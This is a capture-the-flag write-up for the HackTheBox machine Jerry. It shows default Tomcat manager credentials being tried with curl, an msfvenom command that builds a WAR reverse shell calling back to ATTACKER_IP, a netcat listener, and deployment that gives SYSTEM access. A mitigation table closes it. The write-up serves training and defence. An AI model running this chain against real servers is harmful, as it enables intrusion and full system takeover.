# Jerry — HackTheBox Machine Writeup

## Overview

| Field      | Details              |
|------------|----------------------|
| Platform   | HackTheBox           |
| OS         | Windows              |
| Difficulty | Easy                 |

**Attack Path:**
Nmap → Apache Tomcat Manager Discovery → Default Credential Testing → WAR File Deployment → Reverse Shell → SYSTEM

---

## Enumeration

### Nmap Scan

```bash
nmap -p- -sV -sC -T4 -n -Pn <TARGET_IP>
```

**Results:**

```
8080/tcp open  http  Apache Tomcat/Coyote JSP engine 1.1
```

Only one port open. Apache Tomcat on 8080 is the entire attack surface.

---

## Web Enumeration

### Default Page

Visiting `http://<TARGET_IP>:8080/` displayed the default Apache Tomcat installation page. Two key pieces of information immediately visible:

- **Version:** Apache Tomcat 7.0.88
- **Manager App link:** `/manager/html`

The Tomcat Manager App is the admin panel used to deploy, start, stop, and remove web applications. Getting access to it means being able to deploy code that Tomcat will execute.

---

## Credential Testing

Navigating to `/manager/html` triggered a Basic Authentication prompt.

### Why Tomcat Credentials Matter

Tomcat has a role-based access system defined in `tomcat-users.xml`. Different roles allow different levels of access:

| Role | Access |
|------|--------|
| manager-status | View server status only |
| manager-gui | Full HTML Manager interface |
| manager-script | Text-based deploy API |
| manager-jmx | JMX proxy access |

Getting **manager-script** or **manager-gui** is the goal since both allow WAR deployment.

### Testing Common Credentials

```bash
# Test if credentials work and what access level they have
curl -u admin:admin "http://<TARGET_IP>:8080/manager/text/list"
curl -u tomcat:s3cret "http://<TARGET_IP>:8080/manager/text/list"
curl -u tomcat:tomcat "http://<TARGET_IP>:8080/manager/text/list"
```

**Results:**
- `admin:admin` → 403 (has manager-status only, cannot deploy)
- `tomcat:s3cret` → `OK - Listed applications for virtual host localhost` ✓
- `tomcat:tomcat` → 401 (wrong credentials)

`tomcat:s3cret` has the **manager-script** role, which allows WAR deployment via the text interface.

**Note:** The error page itself hinted at `tomcat:s3cret` in its example configuration. On real engagements, error pages often leak useful information.

---

## Initial Foothold — WAR File Deployment

### What is a WAR File?

A WAR (Web Application Archive) is a zip file containing a Java web application. Tomcat deploys these and serves them as live web apps. By deploying a WAR containing a JSP reverse shell, Tomcat executes the shell when you visit the app's URL.

### Step 1 — Generate the Malicious WAR

```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -f war -o shell.war
```

**Flag breakdown:**
- `-p java/jsp_shell_reverse_tcp` — JSP reverse shell payload (runs inside Tomcat's Java runtime)
- `LHOST` / `LPORT` — baked into the payload so it knows where to connect back
- `-f war` — package as a WAR file
- `-o shell.war` — output filename

### Step 2 — Start the Listener

```bash
nc -lvnp 4444
```

### Step 3 — Deploy the WAR

```bash
curl -u tomcat:s3cret "http://<TARGET_IP>:8080/manager/text/deploy?path=/shell" -T shell.war
```

**Expected response:**
```
OK - Deployed application at context path [/shell]
```

The WAR is now live. Tomcat extracted it and is serving it at `/shell/`.

**Why curl and not the browser?**
The HTML Manager (`/manager/html`) has CSRF protection that blocks browser-based navigation tricks. The text interface (`/manager/text`) is designed for scripts and tools, so it has no such protection. Both require valid credentials but the text interface just processes the request directly.

### Step 4 — Trigger the Shell

```bash
curl http://<TARGET_IP>:8080/shell/
```

Or visit the URL in a browser. Tomcat executes the JSP, which connects back to your nc listener.

---

## Shell Access

```
connect to [ATTACKER_IP] from (UNKNOWN) [TARGET_IP]
Microsoft Windows [Version 6.3.9600]

C:\apache-tomcat-7.0.88> whoami
nt authority\system
```

**SYSTEM immediately, no privilege escalation needed.**

Tomcat was running as `NT AUTHORITY\SYSTEM`. Any code Tomcat executes inherits that privilege level. This is a common misconfiguration: services should run as low-privilege accounts, not SYSTEM.

---

## Flags

Both flags are stored in a single file:

```
C:\Users\Administrator\Desktop\flags\2 for the price of 1.txt
```

```cmd
type "2 for the price of 1.txt"
```

Both user and root flags returned together.

---

## Lessons Learned

| Finding | Impact | Mitigation |
|---------|--------|------------|
| Default Tomcat credentials (tomcat:s3cret) | Full Manager access → RCE | Change default credentials, use strong passwords |
| Manager App publicly accessible | Anyone can attempt authentication | Restrict Manager access to localhost or internal IPs only |
| Tomcat running as SYSTEM | Instant privilege escalation | Run Tomcat as a low-privilege dedicated service account |
| WAR deployment enabled | Arbitrary code execution | Disable WAR deployment in production if not needed |

---

## Key Concepts

**WAR File Exploitation:** Tomcat's deploy feature is a legitimate admin function. The attack uses it exactly as intended, just with a malicious payload. No CVE, no memory corruption, just a misconfigured service with weak credentials.

**Role-Based Access:** A 403 from Tomcat does not always mean wrong password. It can mean the account exists but lacks the required role. Test multiple credentials and endpoints to identify the access level of each account found.

**Service Privilege Inheritance:** Whatever account runs a service is the account you get when you exploit it. A web shell on a SYSTEM-level service gives you SYSTEM. Always check what account the service runs as during enumeration.

---

## Tools Used

- `nmap` — port and service enumeration
- `curl` — credential testing and WAR deployment
- `msfvenom` — malicious WAR payload generation
- `netcat` — reverse shell listener
